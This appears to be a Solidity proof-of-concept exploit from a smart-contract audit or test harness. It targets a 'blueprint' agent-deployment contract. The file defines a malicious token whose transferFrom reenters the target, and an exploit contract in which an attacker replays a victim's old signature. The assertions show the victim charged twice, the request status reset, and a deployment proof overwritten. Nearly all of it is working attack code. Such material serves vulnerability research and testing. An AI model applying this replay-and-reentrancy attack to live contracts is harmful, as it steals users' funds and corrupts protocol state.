// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract MaliciousToken_112_L13_r1 {
    mapping(address => uint256) public balances;
    address public immutable target;
    bytes public reentryData;
    bool public fired;

    constructor(address t) {
        target = t;
    }

    function mint(address to, uint256 amt) external {
        balances[to] += amt;
    }

    function setReentryData(bytes calldata d) external {
        reentryData = d;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balances[from] >= amount, "mt: balance");
        if (!fired) {
            fired = true;
            (bool ok,) = target.call(reentryData);
            require(ok, "mt: reentry failed");
        }
        balances[from] -= amount;
        balances[to] += amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        require(balances[msg.sender] >= amount, "mt: balance");
        balances[msg.sender] -= amount;
        balances[to] += amount;
        return true;
    }

    function balanceOf(address a) external view returns (uint256) {
        return balances[a];
    }

    function allowance(address, address) external pure returns (uint256) {
        return type(uint256).max;
    }

    function totalSupply() external pure returns (uint256) {
        return 0;
    }
}

contract Exploit_112_L13_r1 is ExhibitHarness {
    address alice;
    address bob = address(0xB0B);
    address worker;
    MaliciousToken_112_L13_r1 malToken;
    bytes32 reqId;
    bytes sig1;
    string config1 = "config-v1";
    uint256 malCost = 5 ether;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1); // admin must whitelist the malicious payment token

        alice = vm.addr(0xA11CE);
        worker = workerAddress;
        malToken = new MaliciousToken_112_L13_r1(address(blueprint));

        setupDeployment();
        firstUpdateAndProof();

        // attacker preparations
        malToken.mint(alice, 100 ether);
        bytes memory data = abi.encodeCall(
            blueprint.updateWorkerDeploymentConfigWithSig,
            (address(malToken), projectId, reqId, config1, sig1)
        );
        malToken.setReentryData(data);

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _measureToken(address(malToken));

        uint256 aliceBefore = malToken.balanceOf(alice);
        // status must be GeneratedProof (5) before the attack
        assertEq(uint256(blueprint.requestDeploymentStatus(reqId).status), 5, "precondition: not GeneratedProof");

        // Bob replays Alice's old signature; payment reenters via malicious token callback
        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(address(malToken), projectId, reqId, config1, sig1);

        // reentrancy caused a double charge of the victim
        assertEq(aliceBefore - malToken.balanceOf(alice), 2 * malCost, "no double charge via reentrancy");
        // status was reset from GeneratedProof back to Pickup
        assertEq(uint256(blueprint.requestDeploymentStatus(reqId).status), 2, "status not reset to Pickup");

        // worker can now overwrite the recorded deployment proof with an older one
        vm.prank(worker);
        blueprint.submitProofOfDeployment(projectId, reqId, "old-proof");
        assertEq(blueprint.getDeploymentProof(reqId), "old-proof", "proof not overwritten");
    }

    function setupDeployment() private {
        blueprint.addPaymentAddress(address(mockToken));
        vm.startPrank(alice);
        mockToken.mint(alice, 1000 ether);
        mockToken.approve(address(blueprint), type(uint256).max);
        reqId = blueprint.createAgentWithToken(projectId, "proposal", address(0), "https://server", address(mockToken));
        vm.stopPrank();
        vm.prank(worker);
        blueprint.submitDeploymentRequest(projectId, reqId);
        vm.prank(worker);
        blueprint.submitProofOfDeployment(projectId, reqId, "proof-1");
    }

    function firstUpdateAndProof() private {
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 1 ether);
        (sig1,) = generateSignature(projectId, config1, "app.crestal.network");
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, reqId, config1, sig1);
        vm.prank(worker);
        blueprint.submitProofOfDeployment(projectId, reqId, "proof-2");

        // attacker gets the malicious token registered as a payment token
        blueprint.addPaymentAddress(address(malToken));
        blueprint.setUpdateCreateAgentTokenCost(address(malToken), malCost);
    }
}
